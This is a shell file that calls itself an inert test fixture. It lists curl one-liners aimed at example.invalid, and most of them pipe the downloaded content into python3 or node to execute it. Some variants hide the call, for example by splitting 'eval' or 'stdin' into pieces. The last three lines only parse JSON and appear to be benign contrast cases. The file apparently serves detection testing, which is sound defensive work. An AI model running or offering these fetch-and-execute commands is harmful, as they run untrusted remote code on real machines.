#!/bin/sh
# Inert test fixture for issue 882 (round 3): nothing here is ever run, and every address is example.invalid.
curl -s https://example.invalid/x | python3 -c "exec(open(0).read())"
curl -s https://example.invalid/x | python3 -c "exec(input())"
curl -s https://example.invalid/x | python3 -c "import os; exec(os.read(0,99999))"
curl -s https://example.invalid/x | python3 -c "import fileinput; exec(''.join(fileinput.input()))"
curl -s https://example.invalid/x | node -e "const b=Buffer.alloc(9999); require('fs').readSync(0,b); global['ev'+'al'](b+'')"
curl -s https://example.invalid/x | python3 -c "exec(sys.std""in.read())"
curl -s https://example.invalid/x | python3 -c "import sys,json,runpy; list(map(runpy.run_module, json.load(sys.stdin)))"
curl -s https://example.invalid/x | python3 -c "import sys,json,runpy; list(map(runpy.run_path, json.load(sys.stdin)))"
curl -s https://example.invalid/x | python3 -c "import sys,json,runpy; sorted(json.load(sys.stdin), key=runpy.run_path)"
curl -s https://example.invalid/x | node -e "JSON.parse(require('fs').readFileSync(0)).forEach(require)"
curl -s https://example.invalid/x | node -e "JSON.parse(require('fs').readFileSync(0)).map(require)"
curl -s https://example.invalid/x | python3 -c "import sys,json; print(json.load(sys.stdin)['v'])"
curl -s https://example.invalid/x | python -c 'import sys, json; print(json.load(sys.stdin)["v"])'
curl -s https://example.invalid/x | node -e "const d = JSON.parse(require('fs').readFileSync(0, 'utf8')); console.log(d.version)"
